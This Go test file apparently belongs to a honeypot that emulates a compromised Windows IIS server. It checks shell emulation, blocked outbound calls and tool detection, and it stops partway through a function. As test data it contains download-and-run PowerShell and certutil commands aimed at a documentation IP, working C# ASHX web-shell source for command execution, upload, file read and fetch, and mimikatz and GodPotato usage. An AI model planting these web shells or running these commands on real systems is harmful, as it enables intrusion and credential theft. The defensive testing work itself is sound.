package winshell

import (
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"labrea/internal/shell"
)

func testHost(t testing.TB) *Host {
	h := &Host{
		Hostname: "BWP-WEB01", Addr: "10.20.2.10", Prefix: 24, Gateway: "10.20.2.1", DNS: []string{"10.20.1.10"},
		Domain: "BWPAY", DNSDomain: "corp.brindlewoodpay.com", OS: "windows-server-2019", InstallDate: "2024-03-11", UptimeD: 14,
		Users:  []User{{Name: `iis apppool\bwpay`, SID: "S-1-5-82-1", Privs: []string{"SeAssignPrimaryTokenPrivilege Disabled", "SeImpersonatePrivilege Enabled"}}},
		Local:  []string{"Administrator", "DefaultAccount", "Guest", "WDAGUtilityAccount"},
		Admins: []string{"Administrator", `BWPAY\Domain Admins`},
		Files: map[string]string{
			`C:\inetpub\bwpay\web.config`:   "<configuration>\r\n  <connectionStrings>\r\n    <add name=\"db\" connectionString=\"Host=bwp-db01;Password=x\" />\r\n  </connectionStrings>\r\n</configuration>\r\n",
			`C:\inetpub\bwpay\Default.aspx`: "<%@ Page %>",
		},
		Dirs:     []string{`C:\inetpub\bwpay\uploads\kyc`},
		Writable: []string{`C:\inetpub\bwpay\uploads`},
		Peers:    map[string]string{"bwp-db01": "10.20.3.15", "bwp-dc01": "10.20.1.10"},
		Egress:   "timeout", Quota: 1 << 20,
	}
	if err := h.Fill(); err != nil {
		t.Fatal(err)
	}
	return h.Clone()
}

var tools = []Tool{
	{Name: "mimikatz", Names: []string{"mimikatz"}, Markers: []string{"gentilkiwi"}, Class: "lateral",
		Banner: "\n  .#####.   mimikatz 2.2.0 (x64)\n", Args: []ToolArgs{{Match: `privilege::debug`, Out: "ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061\n"}}, Default: "mimikatz # \n"},
	{Name: "godpotato", Names: []string{"godpotato"}, Markers: []string{"GodPotato"}, Detect: "HackTool:Win64/GodPotato.A"},
}

func TestCmd(t *testing.T) {
	cases := []struct{ line, want, not string }{
		{"whoami", "iis apppool\\bwpay\r\n", ""},
		{"whoami /priv", "SeImpersonatePrivilege        Impersonate a client after authentication Enabled", ""},
		{"hostname", "BWP-WEB01", ""},
		{"echo hello & echo world", "hello \r\nworld\r\n", ""}, // echo keeps the blank before &
		{"cd C:\\inetpub\\bwpay && dir", "web.config", ""},
		{"dir c:\\INETPUB\\BWPAY\\*.config", " Directory of C:\\inetpub\\bwpay", "Default.aspx"},
		{"type C:\\inetpub\\bwpay\\web.config | findstr /i password", "Password=x", "configuration"},
		{"systeminfo", "Domain:                    corp.brindlewoodpay.com", ""},
		{"ipconfig", "IPv4 Address. . . . . . . . . . . : 10.20.2.10", ""},
		{"tasklist", "lsass.exe", ""},
		{"netstat -ano", "0.0.0.0:445", ""},
		{"net localgroup administrators", "BWPAY\\Domain Admins", ""},
		{"set COMPUTERNAME", "COMPUTERNAME=BWP-WEB01", ""},
		{"echo %COMPUTERNAME%", "BWP-WEB01", ""},
		{"foo", "'foo' is not recognized", ""},
		{"type C:\\Windows\\System32\\config\\SAM", "Access is denied.", ""},
		{"echo x > C:\\Windows\\x.txt", "Access is denied.", ""},
		{"ver", "10.0.17763", ""},
		{"powershell -c whoami", "iis apppool\\bwpay", ""},
		{"powershell -c \"Get-ChildItem C:\\inetpub\\bwpay\"", "web.config", ""},
		{"powershell -enc dwBoAG8AYQBtAGkA", "iis apppool\\bwpay", ""}, // "whoami" in UTF-16LE
		{"cmd /c \"echo nested\"", "nested", ""},
		{"net use \\\\bwp-dc01\\C$ /user:BWPAY\\svc_settle Winter2026", "System error 1326", ""},
		{"timeout /t 5", "Input redirection is not supported", ""},
	}
	for _, c := range cases {
		o := Run(testHost(t), c.line, tools)
		all := o.Stdout + o.Stderr
		if !strings.Contains(all, c.want) || c.not != "" && strings.Contains(all, c.not) {
			t.Errorf("%s:\n%s", c.line, all)
		}
	}
}

func TestEgressNeverSucceeds(t *testing.T) {
	for _, line := range []string{
		"certutil -urlcache -split -f http://203.0.113.7/a.exe C:\\Windows\\Temp\\a.exe",
		"curl.exe http://203.0.113.7:8080/x",
		"powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\"",
		"powershell iwr http://203.0.113.7/b -OutFile b",
	} {
		o := Run(testHost(t), line, tools)
		if len(o.Targets) == 0 || !strings.Contains(o.Targets[0], "203.0.113.7") || o.Sleep == 0 {
			t.Errorf("%s: targets %v sleep %v\n%s%s", line, o.Targets, o.Sleep, o.Stdout, o.Stderr)
		}
		if strings.Contains(o.Stdout, "successfully") {
			t.Errorf("%s reported success", line)
		}
	}
}

func TestUploadCopyAndTools(t *testing.T) {
	h := testHost(t)
	dir := `C:\inetpub\bwpay\uploads\kyc\CUS-100200`
	if e := h.mkdir(dir); e != "" {
		t.Fatal(e)
	}
	for name, data := range map[string]string{"mk.jpg": "MZ\x00\x00 gentilkiwi", "gp.jpg": "MZ\x00GodPotato", "x.jpg": "MZ\x00\x00 something"} {
		inf := FileInfo(tools, name, []byte(data))
		if inf.Data != "" {
			t.Fatal("binary content kept")
		}
		if e := h.write(dir+`\`+name, inf.Data, inf); e != "" {
			t.Fatal(e)
		}
	}
	saved := h.Changes
	h2 := testHost(t)
	h2.Apply(saved)
	o := Run(h2, `cd `+dir+` & copy mk.jpg mk.exe & copy gp.jpg gp.exe & copy x.jpg x.exe & dir`, tools)
	if !strings.Contains(o.Stdout, "mk.exe") || !strings.Contains(o.Stdout, "1 file(s) copied.") {
		t.Fatalf("copy/dir:\n%s%s", o.Stdout, o.Stderr)
	}
	h3 := testHost(t)
	h3.Apply(saved)
	h3.Apply(h2.Changes)
	o = Run(h3, dir+`\mk.exe "privilege::debug"`, tools)
	if !strings.Contains(o.Stdout, "mimikatz 2.2.0") || !strings.Contains(o.Stdout, "c0000061") || o.Class != "lateral" {
		t.Errorf("mimikatz profile:\n%s%s", o.Stdout, o.Stderr)
	}
	o = Run(h3, dir+`\gp.exe -cmd whoami`, tools)
	if !strings.Contains(o.Stderr, "contains a virus") || len(o.Events) < 2 || o.Events[1].Threat == "" {
		t.Errorf("detection: %+v\n%s", o.Events, o.Stderr)
	}
	if c, ok := h3.Changes[dir+`\gp.exe`]; !ok || !c.Gone {
		t.Error("detected tool not quarantined")
	}
	h3.AppLocker = true
	o = Run(h3, dir+`\x.exe`, tools)
	if !strings.Contains(o.Stderr, "blocked by group policy") {
		t.Errorf("unknown program: %s", o.Stderr)
	}
}

func TestHandlers(t *testing.T) {
	h := testHost(t)
	dir := `C:\inetpub\bwpay\uploads\kyc\CUS-100200`
	h.mkdir(dir)
	shells := map[string]string{
		"sh.ASHX":  `<%@ WebHandler Language="C#" Class="H" %> using System.Diagnostics; public class H : IHttpHandler { public void ProcessRequest(HttpContext ctx) { var p = new ProcessStartInfo("cmd.exe"); p.Arguments = "/c " + ctx.Request["c"]; p.RedirectStandardOutput = true; var m = ctx.Request["m"]; ctx.Response.Write(Process.Start(p).StandardOutput.ReadToEnd()); } public bool IsReusable { get { return false; } } }`,
		"put.ASHX": "<%@ WebHandler Language=\"C#\" Class=\"P\" %>\nusing System.IO;\npublic class P : IHttpHandler { public void ProcessRequest(HttpContext c) {\n string p = c.Request[\"p\"];\n c.Request.Files[0].SaveAs(c.Server.MapPath(p));\n} }",
		"f.ASHX":   "<%@ WebHandler Language=\"C#\" Class=\"F\" %>\npublic class F : IHttpHandler { public void ProcessRequest(HttpContext c) {\n c.Response.TransmitFile(c.Request[\"p\"]);\n} }",
		"g.ASHX":   "<%@ WebHandler Language=\"C#\" Class=\"G\" %>\npublic class G : IHttpHandler { public void ProcessRequest(HttpContext c) {\n var w = new System.Net.WebClient();\n c.Response.Write(w.DownloadString(c.Request[\"u\"]));\n} }",
		"x.ASHX":   "<%@ WebHandler Language=\"C#\" Class=\"X\" %> eval(base64_decode('...'))",
		"n.ASHX":   "public class N {}",
	}
	for n, code := range shells {
		inf := FileInfo(tools, n, []byte(code))
		h.write(dir+`\`+n, inf.Data, inf)
	}
	world := h.Changes
	serve := func(name string, params map[string]string, file []byte) Response {
		hh := testHost(t)
		hh.Apply(world)
		return Serve(Request{Host: hh, Path: dir + `\` + name, Method: "POST", Params: params, File: file, Tools: tools})
	}
	r := serve("sh.ASHX", map[string]string{"c": "whoami", "m": "x"}, nil)
	if r.Handler.Role != "command" || r.Handler.Arg != "c" || r.Body != "iis apppool\\bwpay\r\n" || r.Events[0].Parent == "" {
		t.Errorf("command shell: %+v %q", r.Handler, r.Body)
	}
	if !strings.HasSuffix(r.Events[0].Image, `\csc.exe`) {
		t.Errorf("no compile on first request: %+v", r.Events)
	}
	hh := testHost(t)
	hh.Apply(world)
	hh.Apply(r.Changes)
	if r2 := Serve(Request{Host: hh, Path: dir + `\sh.ASHX`, Params: map[string]string{"c": "ver"}, Tools: tools}); strings.HasSuffix(r2.Events[0].Image, `\csc.exe`) {
		t.Errorf("compiled twice: %+v", r2.Events)
	}
	r = serve("put.ASHX", map[string]string{"p": "ps.jpg"}, []byte("MZ\x00\x00GodPotato"))
	if r.Handler.Role != "put" || r.Changes[dir+`\ps.jpg`].Tool != "godpotato" {
		t.Errorf("put shell: %+v %+v %s", r.Handler, r.Changes, r.Error)
	}
	r = serve("f.ASHX", map[string]string{"p": `C:\inetpub\bwpay\web.config`}, nil)
	if r.Handler.Role != "file" || !strings.Contains(r.Body, "connectionStrings") || r.Class != "discover" {
		t.Errorf("file shell: %+v %q", r.Handler, r.Body)
	}
	r = serve("g.ASHX", map[string]string{"u": "http://203.0.113.9/x"}, nil)
	if r.Handler.Role != "fetch" || r.Status != 500 || len(r.Targets) != 1 {
		t.Errorf("fetch shell: %+v %+v", r.Handler, r)
	}
	if r = serve("x.ASHX", nil, nil); r.Status != 500 || r.Handler.Role != "unknown" {
		t.Errorf("unknown shell: %+v", r)
	}
	if r = serve("n.ASHX", nil, nil); r.Status != 500 || !strings.Contains(r.Error, "parser") {
		t.Errorf("no directive: %+v", r)
	}
}

func TestChangesSurviveApply(t *testing.T) {
	h := testHost(t)
	Run(h, `md C:\inetpub\bwpay\uploads\a\b & echo hi> C:\inetpub\bwpay\uploads\a\b\t.txt`, nil)
	h2 := testHost(t)
	h2.Apply(h.Changes)
	o := Run(h2, `type c:\INETPUB\bwpay\uploads\A\b\T.TXT & del C:\inetpub\bwpay\uploads\a\b\t.txt & dir C:\inetpub\bwpay\uploads\a\b`, nil)
	if !strings.HasPrefix(o.Stdout, "hi\r\n") || !strings.Contains(o.Stdout, "<DIR>          ..") || !strings.Contains(o.Stdout, "0 File(s)") || o.Stderr != "" {
		t.Errorf("%q %q", o.Stdout, o.Stderr)
	}
	_ = shell.Change{}
}

func FuzzRun(f *testing.F) {
	for _, s := range []string{"whoami /all", "dir /s /b C:\\inetpub", "echo a>b & type b | findstr a", "cmd /c \"cmd /c ver\"",
		"powershell -c \"gci; $env:path; iwr http://x\"", "copy a b", "set x=1 && echo %x%", "certutil -decode a b", "net use \\\\a\\b",
		"for /L %i in (1,1,3) do @echo %i", "for /f \"tokens=2 delims=,\" %a in ('hostname') do echo %a", "if not exist a (echo b) else (echo c)",
		"set /a x=(1+2)*-3%2 & set /a x*=4", "goto x & call :y", "(whoami) > %TEMP%\\o 2> %TEMP%\\e & (echo a & (echo b)) | find \"b\"", "powershell -c \"gps | ? {$_.Id -gt 600} | sort Id -desc | select -First 2 | fl\""} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, line string) {
		h := testHost(t)
		Run(h, line, tools)
		for _, raw := range []string{line} {
			Serve(Request{Host: h, Path: `C:\inetpub\bwpay\web.config`, Params: map[string]string{"c": raw}, Tools: tools})
		}
	})
}

func TestForIf(t *testing.T) {
	cases := []struct{ line, want, not string }{
		{"for %i in (a b,c) do @echo x%i", "xa\r\nxb\r\nxc\r\n", ""},
		{"for /L %i in (1,1,3) do @echo n%i", "n1\r\nn2\r\nn3\r\n", "n4"},
		{"for %f in (C:\\inetpub\\bwpay\\*.config) do @echo got %f", "got C:\\inetpub\\bwpay\\web.config", ""},
		{"for %i in (a) do echo %i", ">echo a\r\n", ""},
		{"for /f \"tokens=1,2 delims=,\" %a in (\"one,two\") do @echo %b-%a", "two-one", ""},
		{"for /f %u in ('hostname') do @echo host=%u", "host=BWP-WEB01", ""},
		{"if exist C:\\inetpub\\bwpay\\web.config echo yes", "yes", ""},
		{"if not exist C:\\nope.txt (echo missing) else (echo there)", "missing", "there"},
		{"if /i \"%COMPUTERNAME%\"==\"bwp-web01\" echo same", "same", ""},
		{"if 5 GTR 10 (echo big) else (echo small)", "small", "big"},
		{"if defined COMPUTERNAME echo def", "def", ""},
		{"for /f \"usebackq tokens=2 delims=-\" %a in (`echo a-b-c`) do @echo [%a]", "[b]", ""},
		{"for /f \"usebackq\" %a in ('lit eral') do @echo [%a]", "[lit]", ""},
		{"for /f \"usebackq delims=<>\" %a in (\"C:\\inetpub\\bwpay\\web.config\") do @echo [%a]", "[configuration]", ""},
		{"call echo called", "called", ""},
		{"for %f in (C:\\inetpub\\bwpay\\web.config) do @echo %~nxf %~dpf %~nf %~xf", "web.config C:\\inetpub\\bwpay\\ web .config", ""},
		{"for %f in (\"a b\") do @echo [%~f]", "[a b]", ""},
		{"for /r C:\\inetpub %f in (*.config *.aspx) do @echo got %f", "got C:\\inetpub\\bwpay\\web.config\r\ngot C:\\inetpub\\bwpay\\Default.aspx\r\n", "uploads"},
		{"for /r C:\\inetpub\\bwpay %d in (.) do @echo %d", "C:\\inetpub\\bwpay\\.\r\nC:\\inetpub\\bwpay\\uploads\\.\r\nC:\\inetpub\\bwpay\\uploads\\kyc\\.\r\n", ""},
		{"for /d %d in (C:\\inetpub\\bwpay\\*) do @echo dir %d", "dir C:\\inetpub\\bwpay\\uploads", "web.config"},
		{"for %f in (C:\\inetpub\\bwpay\\*) do @echo f %f", "f C:\\inetpub\\bwpay\\web.config", "uploads"},
		{"start /b cmd /c echo inline", "inline", ""},
		{"start \"\" cmd /c echo hidden & echo shown", "shown", "hidden"},
		// a (block) shares its redirections, as the NemesIIS tools send their commands
		{"(whoami & hostname) > C:\\Windows\\Temp\\o 2> C:\\Windows\\Temp\\e & echo END>>C:\\Windows\\Temp\\o & type C:\\Windows\\Temp\\o", "iis apppool\\bwpay\r\nBWP-WEB01\r\nEND", ""},
		{"(echo \")\") & echo z", "\")\"\r\nz", ""},
		{"echo (x)", "(x)", ""},
	}
	for _, c := range cases {
		o := Run(testHost(t), c.line, tools)
		all := o.Stdout + o.Stderr
		if !strings.Contains(all, c.want) || c.not != "" && strings.Contains(all, c.not) {
			t.Errorf("%s:\n%q", c.line, all)
		}
	}
}

func TestArgv(t *testing.T) {
	for in, want := range map[string]string{
		`-c "echo \"a b\""`:     `-c|echo "a b"`,
		`a\\\"b "c d\\" e`:      `a\"b|c d\|e`,
		`C:\Temp\x "C:\Pro g\"`: `C:\Temp\x|C:\Pro g"`,
	} {
		if got := strings.Join(argv(in), "|"); got != want {
			t.Errorf("%s: %s, want %s", in, got, want)
		}
	}
	if o := Run(testHost(t), `echo (x) & echo done`, nil); o.Stdout != "(x) \r\ndone\r\n" {
		t.Errorf("%q", o.Stdout)
	}
}

func TestFolderTimeFollowsEntries(t *testing.T) {
	d := `C:\inetpub\bwpay\uploads\kyc`
	for _, c := range []struct {
		cmd     string
		changed bool
	}{{`echo x > ` + d + `\old.txt`, false}, {`echo x > ` + d + `\new.txt`, true}, {`md ` + d + `\sub`, true}, {`del ` + d + `\old.txt`, true}} {
		h := testHost(t)
		h.Files[d+`\old.txt`] = "x"
		h.Fill()
		before := h.mtime(d)
		if o := Run(h, c.cmd, nil); o.Exit != 0 || h.mtime(d).After(before) != c.changed {
			t.Errorf("%s: %+v; folder %v then %v", c.cmd, o, before, h.mtime(d))
		}
	}
}

func TestBaseTimesStayPut(t *testing.T) {
	h := testHost(t)
	p := `C:\inetpub\bwpay\web.config`
	a, b := h.mtime(p), h.boot()
	time.Sleep(1100 * time.Millisecond)
	if !h.mtime(p).Equal(a) || !h.boot().Equal(b) || time.Since(b) < 0 || time.Since(b) > time.Duration(h.UptimeD+30)*24*time.Hour {
		t.Fatalf("mtime %v then %v, boot %v then %v", a, h.mtime(p), b, h.boot())
	}
}

func TestCdUp(t *testing.T) {
	h := testHost(t)
	h.Cwd = `C:\inetpub\bwpay`
	if o := Run(h, `cd .. & cd & cd ..\.. & cd & dir /b ..\inetpub`, nil); !strings.HasPrefix(o.Stdout, "C:\\inetpub\r\nC:\\\r\nbwpay\r\n") {
		t.Errorf("%q %q", o.Stdout, o.Stderr)
	}
}

func TestPSLocationPath(t *testing.T) {
	for _, s := range []string{"(get-location).path", "(Get-Location).Path", "$pwd.Path"} {
		if o := Run(testHost(t), "powershell -c "+s, nil); o.Stdout != "C:\\Windows\\system32\r\n" {
			t.Errorf("%s: %q %q", s, o.Stdout, o.Stderr)
		}
	}
}

func TestPSTextFilters(t *testing.T) {
	for line, want := range map[string]string{
		`powershell -c "ipconfig | Select-String IPv4"`:                                      "\r\n   IPv4 Address. . . . . . . . . . . : 10.20.2.10\r\n\r\n",
		`powershell -c "Get-Content C:\inetpub\bwpay\web.config | findstr Password"`:         "    <add name=\"db\" connectionString=\"Host=bwp-db01;Password=x\" />\r\n",
		`powershell -c "Get-Content C:\inetpub\bwpay\web.config | select -First 2"`:          "<configuration>\r\n  <connectionStrings>\r\n",
		`powershell -c "Get-Content C:\inetpub\bwpay\web.config | findstr CONNECTIONSTRING"`: "",
	} {
		if o := Run(testHost(t), line, nil); o.Stdout != want {
			t.Errorf("%s:\n%q\n%q", line, o.Stdout, o.Stderr)
		}
	}
}

func TestRecon(t *testing.T) {
	h := testHost(t)
	h.Hotfixes = []string{"KB5005112", "KB5034127"}
	h.Logons = []string{`BWPAY\j.doe`}
	for line, want := range map[string]string{
		"arp -a":                                h.Gateway + "             12-34-56-78-9a-bc     dynamic",
		"route print":                           "0.0.0.0          0.0.0.0",
		"wmic os get caption,osarchitecture":    "Caption                                   OSArchitecture",
		"wmic qfe get hotfixid":                 "HotFixID   \r\nKB5005112  \r\nKB5034127",
		"wmic computersystem get domain":        h.DNSDomain,
		"wmic process list brief":               "lsass.exe",
		"wmic os get nosuch":                    "Invalid query",
		"quser":                                 "bwpay\\j.doe",
		"where whoami":                          `C:\Windows\System32\whoami.exe`,
		"where nosuch":                          "Could not find files",
		"klist":                                 "Cached Tickets: (0)",
		"sc query w3svc":                        "STATE              : 4  RUNNING",
		"sc query wuauserv":                     "STATE              : 1  STOPPED",
		`icacls C:\inetpub\bwpay\uploads`:       "C:\\inetpub\\bwpay\\uploads IIS APPPOOL\\bwpay:(OI)(CI)(M)\r\n",
		`attrib +h C:\inetpub\bwpay\web.config`: "Access denied - C:\\inetpub\\bwpay\\web.config",
		"sc query type= service state= all":     "SERVICE_NAME: RemoteRegistry",
		`powershell -c "Get-Service | ? Status -eq Stopped | select -First 1"`: "Stopped AppIDSvc",
		"sc query nosuch":                "FAILED 1060",
		"sc create x binpath= c:\\x.exe": "OpenSCManager FAILED 5",
		"sc qc w3svc":                    "svchost.exe -k iissvcs",
		"net start":                      "   World Wide Web Publishing Service",
		"net accounts":                   "Lockout threshold:",
		`powershell -c "$PSVersionTable.PSVersion"`: "5      1      17763  6532",
		"getmac": "\\Device\\Tcpip_{",
	} {
		o := Run(h, line, tools)
		if got := o.Stdout + o.Stderr; !strings.Contains(got, want) || len(o.Uncovered) > 0 {
			t.Errorf("%s: want %q in %q (uncovered %v)", line, want, got, o.Uncovered)
		}
	}
}

func TestBatchGoto(t *testing.T) {
	h := testHost(t)
	dir := h.Writable[0]
	h.Files[dir+`\a.bat`] = "@echo off\r\nset n=0\r\n:loop\r\nset /a n=n+1\r\nif %n% LSS 3 goto loop\r\necho n=%n%\r\ncall :sub\r\necho back\r\nexit /b 7\r\necho never\r\n:sub\r\necho in sub\r\ngoto :eof\r\n"
	h.Files[dir+`\b.bat`] = ":x\r\n@goto x\r\n"
	h.Files[dir+`\c.bat`] = "@goto nowhere\r\n@echo never\r\n"
	h.Files[dir+`\on.bat`] = "rem x\r\necho hi\r\n@echo off\r\necho quiet\r\n"
	h.Files[dir+`\d.bat`] = "@echo [%1] [%~2] [%3]\r\n@call :s x y\r\n@exit /b\r\n:s\r\n@echo sub %1 %2 of %*\r\n"
	for line, want := range map[string]string{dir + `\a.bat`: "n=3\r\nin sub\r\nback\r\n", dir + `\b.bat`: "", dir + `\c.bat`: "The system cannot find the batch label specified - nowhere\r\n",
		dir + `\d.bat a "b c"`: "[a] [b c] []\r\nsub x y of x y\r\n",
		dir + `\on.bat`:        "\r\nC:\\Windows\\system32>rem x\r\n\r\nC:\\Windows\\system32>echo hi\r\nhi\r\nquiet\r\n"} {
		hh := testHost(t)
		hh.Files = h.Files
		o := Run(hh, line, tools)
		if got := o.Stdout + o.Stderr; got != want || len(o.Uncovered) > 0 {
			t.Errorf("%s: got %q want %q (uncovered %v)", line, got, want, o.Uncovered)
		}
	}
	hh := testHost(t)
	hh.Files = h.Files
	if o := Run(hh, dir+`\a.bat`, tools); o.Exit != 7 {
		t.Errorf("exit /b 7: exit %d", o.Exit)
	}
	if o := Run(testHost(t), `set /a 2+3*(4-1)`, tools); o.Stdout != "11" {
		t.Errorf("set /a: %q", o.Stdout)
	}
	for line, want := range map[string]string{
		`set /a "x=6, x<<=2, x|0x3 ^ 1"`: "26", `set /a 010+~0`: "7", `set /a 1/0`: "Divide by zero error.\r\n",
		`set /a (1`: "Unbalanced parenthesis.\r\n", `set /a 1 2`: "Missing operator.\r\n", `set /a 2147483647+1`: "-2147483648",
		`set /a 08`:   "Invalid number.  Numeric constants are either decimal (17),\r\nhexadecimal (0x11), or octal (021).\r\n",
		`set /a !5*3`: "0",
	} {
		if o := Run(testHost(t), line, tools); o.Stdout+o.Stderr != want {
			t.Errorf("%s: %q", line, o.Stdout+o.Stderr)
		}
	}
	h.Files[dir+`\e.bat`] = "@echo off\r\necho %~dp0-%~z0-%~a0-%~nx0\r\nfor %%f in (%~f0) do echo %%~nxf %%~zf %%~sf\r\nshift\r\necho [%1] [%*] %~nx0\r\nshift /1\r\necho [%0] [%1]\r\n"
	hh = testHost(t)
	hh.Files = h.Files
	short := shortPath(hh.abs(dir)) + `\e.bat`
	size := fmt.Sprint(len(h.Files[dir+`\e.bat`]))
	want := strings.TrimSuffix(dir, `\`) + `\-` + size + "---a---------e.bat\r\ne.bat " + size + " " + short + "\r\n[b] [a b c] a\r\n[a] [c]\r\n"
	if o := Run(hh, dir+`\e.bat a b c`, tools); o.Stdout+o.Stderr != want {
		t.Errorf("shift and %%~: %q want %q", o.Stdout+o.Stderr, want)
	}
	h.Files[dir+`\g.bat`] = "@echo off\r\nfor %%f in (x y) do (\r\n  echo [%%f]\r\n  echo -\r\n)\r\nif exist nothere (\r\n  echo yes\r\n) else (\r\n  echo no\r\n)\r\necho end\r\n"
	hh = testHost(t)
	hh.Files = h.Files
	if o := Run(hh, dir+`\g.bat`, tools); o.Stdout+o.Stderr != "[x]\r\n-\r\n[y]\r\n-\r\nno\r\nend\r\n" || len(o.Uncovered) > 0 {
		t.Errorf("blocks: %q %v", o.Stdout+o.Stderr, o.Uncovered)
	}
	h.Files[dir+`\q.bat`] = "@call :s\r\n@echo not here\r\n:s\r\n@exit 4\r\n"
	hh = testHost(t)
	hh.Files = h.Files
	for line, want := range map[string]int{dir + `\q.bat & echo after`: 4, `exit 3 & echo after`: 3, `exit /b 2 & echo after`: 2} {
		if o := Run(hh, line, tools); o.Stdout+o.Stderr != "" || o.Exit != want {
			t.Errorf("%s: %q exit %d", line, o.Stdout+o.Stderr, o.Exit)
		}
	}
	if got := shortPath(`C:\Program Files\Common Files\a.b.config`); got != `C:\PROGRA~1\COMMON~1\AB~1.CON` {
		t.Errorf("short path %q", got)
	}
}

func TestPSValues(t *testing.T) {
	for line, want := range map[string]string{
		`powershell -c "$a = 'x'; $a + 'y' + 1"`:             "xy1\r\n",
		`powershell -c "$n = 2 + 3; $n + 0.5"`:               "5.5\r\n",
		`powershell -c "$a = \"it's\"; $a | ConvertTo-Json"`: "\"it\\u0027s\"\r\n",
	} {
		o := Run(testHost(t), line, tools)
		if o.Stdout != want || len(o.Uncovered) > 0 {
			t.Errorf("%s: %q %q (uncovered %v)", line, o.Stdout, o.Stderr, o.Uncovered)
		}
	}
	var v any
	json.Unmarshal([]byte(`{"b":[1,2],"a":{"c":true,"d":{"e":{"f":1}}}}`), &v)
	want := "{\n    \"a\":  {\n              \"c\":  true,\n              \"d\":  {\n                        \"e\":  \"@{f=1}\"\n                    }\n          },\n    \"b\":  [\n              1,\n              2\n          ]\n}"
	if got := psJSON(v, 2, false); got != want {
		t.Errorf("json:\n%s\nwant\n%s", got, want)
	}
	if got := psJSON(v, 5, true); got != `{"a":{"c":true,"d":{"e":{"f":1}}},"b":[1,2]}` {
		t.Errorf("compressed: %s", got)
	}
	if got := psFormatValue(map[string]any{"token_type": "Bearer", "expires_in": 3599.0}); got != "\nexpires_in token_type\n---------- ----------\n      3599 Bearer\n\n\n" {
		t.Errorf("table: %q", got)
	}
}

func TestPSObjects(t *testing.T) {
	for line, want := range map[string]string{
		`powershell -c "Get-Process | Where-Object {$_.ProcessName -like 'ls*'}"`:             "    148     33 13311 19016  10.68 644  0 lsass\r\n",
		`powershell -c "gci C:\inetpub\bwpay | select -ExpandProperty FullName"`:              "C:\\inetpub\\bwpay\\Default.aspx\r\nC:\\inetpub\\bwpay\\uploads\r\nC:\\inetpub\\bwpay\\web.config\r\n",
		`powershell -c "Get-Service | ? Name -eq W3SVC"`:                                      "Running W3SVC World Wide Web Publishing Service\r\n",
		`powershell -c "Get-LocalUser | ? Enabled -eq True | select -exp Name"`:               "Administrator\r\n",
		`powershell -c "gps | measure"`:                                                       "Count    : 26\r\n",
		`powershell -c "gps lsass | measure -Property Id -Sum -Max"`:                          "Sum      : 644\r\nMaximum  : 644\r\n",
		`powershell -c "gps | measure Id -av"`:                                                "Property : Id\r\n",
		`powershell -c "Get-Process lsass | fl"`:                                              "Id      : 644\r\nHandles : 148\r\n",
		`powershell -c "Get-Service | where {$_.Name -match '^W3S'} | select Name,StartType"`: "Name  StartType\r\n----  ---------\r\nW3SVC Automatic\r\n",
	} {
		o := Run(testHost(t), line, tools)
		if !strings.Contains(o.Stdout, want) || len(o.Uncovered) > 0 {
			t.Errorf("%s:\n got %q\nwant %q (uncovered %v)", line, o.Stdout, want, o.Uncovered)
		}
	}
}

func TestWebHostFetch(t *testing.T) {
	h := testHost(t)
	h.Web = strings.ToLower(h.Hostname)
	if o := Run(h, `powershell -c "iwr http://localhost/"`, tools); o.Exit != 1 || len(o.Fetch) != 1 || o.Fetch[0] != "fetch GET http://localhost/" {
		t.Fatalf("not recorded: %+v", o)
	}
	h.Answers = map[string]shell.Answer{"fetch GET http://localhost/": {Stdout: "text/html\n<title>Home</title>", Exit: 200}, "fetch GET http://localhost/x": {Stdout: "text/html\nnope", Exit: 404}}
	h.Answers["fetch GET http://"+h.Web+"/"] = h.Answers["fetch GET http://localhost/"]
	h.Answers["fetch GET http://"+h.Addr+"/"] = h.Answers["fetch GET http://localhost/"]
	for line, want := range map[string]string{
		`powershell -c "irm http://localhost/"`:   "<title>Home</title>",
		`powershell -c "iwr http://localhost/"`:   "StatusCode        : 200",
		`powershell -c "curl http://localhost/x"`: "The remote server returned an error: (404) Not Found.",
		`curl.exe -si http://` + h.Web + `/`:      "HTTP/1.1 200 \r\nContent-Type: text/html\r\n",
		`curl.exe -s http://` + h.Addr + `/`:      "<title>Home</title>",
		`curl.exe -s http://bwp-dc01/`:            "",
	} {
		o := Run(h, line, tools)
		if got := o.Stdout + o.Stderr; !strings.Contains(got, want) || len(o.Fetch) > 0 {
			t.Errorf("%s: got %q want %q (fetch %v)", line, got, want, o.Fetch)
		}
	}
}

func TestRenameFolder(t *testing.T) {
	h := testHost(t)
	dir := h.Writable[0]
	o := Run(h, `cd /d `+dir+` & md a\b & echo x> a\b\f.txt & ren a z & type z\b\f.txt & dir /b`, tools)
	if !strings.Contains(o.Stdout, "x \r\n") || !strings.Contains(o.Stdout, "z\r\n") || strings.Contains(o.Stdout, "a\r\n") || o.Stderr != "" {
		t.Fatalf("%q %q", o.Stdout, o.Stderr)
	}
	if o := Run(testHost(t), `ren C:\inetpub\bwpay\uploads x`, tools); !strings.Contains(o.Stderr, "Access is denied") {
		t.Fatalf("%q", o.Stderr)
	}
}

func TestModelTasklistChecked(t *testing.T) {
	h := testHost(t)
	h.Procs = []Proc{{PID: 4, Name: "System"}, {PID: 2210, Name: "w3wp.exe"}}
	head := "Image Name                     PID Session Name        Session#    Mem Usage\n========================= ======== ================ =========== ============\n"
	for row, ok := range map[string]bool{
		"w3wp.exe                      2210 Services                   0     81,220 K": true,
		"sqlservr.exe                  1880 Services                   0    412,004 K": false, // not running here
	} {
		reply, _ := json.Marshal(map[string]any{"stdout": head + row, "exit": 0})
		if _, got := ParseAnswer(h, "tasklist /v", string(reply)); got != ok {
			t.Errorf("%s: %v", row, got)
		}
	}
}

// TestModelGoldAnswers: real-format replies true to the world's BWP-WEB01 are kept; the same kinds of
// reply with an invented address, host or listener are dropped, and the wireserver passes on Azure VMs only.
func TestModelGoldAnswers(t *testing.T) {
	h := testHost(t)
	h.Addr, h.DNSDomain = "10.20.2.11", "corp.brindlewoodpay.example"
	data, err := os.ReadFile("testdata/gold-answers.txt")
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	for lines, i := strings.Split(string(data), "\n"), 0; i+1 < len(lines); i++ {
		q, ok := strings.CutPrefix(lines[i+1], "=> ")
		if !ok || strings.HasPrefix(lines[i], "#") {
			continue
		}
		var reply string
